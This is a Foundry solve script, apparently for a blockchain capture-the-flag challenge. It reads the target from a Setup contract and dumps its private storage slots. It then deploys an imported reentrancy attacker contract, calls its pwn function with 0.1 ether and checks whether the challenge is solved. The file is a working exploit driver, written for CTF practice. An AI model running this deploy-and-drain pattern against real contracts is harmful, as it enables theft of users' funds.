// SPDX-License-Identifier: MIT
// Foundry solve script: deploy the attacker and run every step, re-runnable after an instance reset.
//
//   forge init solve && cd solve && cp ~/CTF/Blockchain/04-payloads/contracts/Reenter.sol src/ && cp ~/CTF/Blockchain/scripts/Solve.s.sol script/
//   export RPC=http://HOST:PORT PK=0x... SETUP=0x...
//   forge script script/Solve.s.sol --rpc-url $RPC --private-key $PK --broadcast -vvvv
//
// NOT compiled here (no Foundry on this machine).
pragma solidity ^0.8.20;

import "forge-std/Script.sol";
import "forge-std/console.sol";
import {Reenter} from "../src/Reenter.sol";

interface ISetup {
    function TARGET() external view returns (address);     // rename to the real getter in Setup.sol
    function isSolved() external view returns (bool);
}

contract Solve is Script {
    function run() external {
        ISetup setup = ISetup(vm.envAddress("SETUP"));
        address target = setup.TARGET();
        console.log("target", target, "balance", target.balance);

        // dump the first storage slots (private variables included)
        for (uint256 i = 0; i < 8; i++) {
            console.logBytes32(vm.load(target, bytes32(i)));
        }

        vm.startBroadcast();                  // each external call below = one real transaction from $PK
        Reenter atk = new Reenter(target);
        atk.pwn{value: 0.1 ether}();
        vm.stopBroadcast();

        console.log("solved:", setup.isSolved());
    }
}
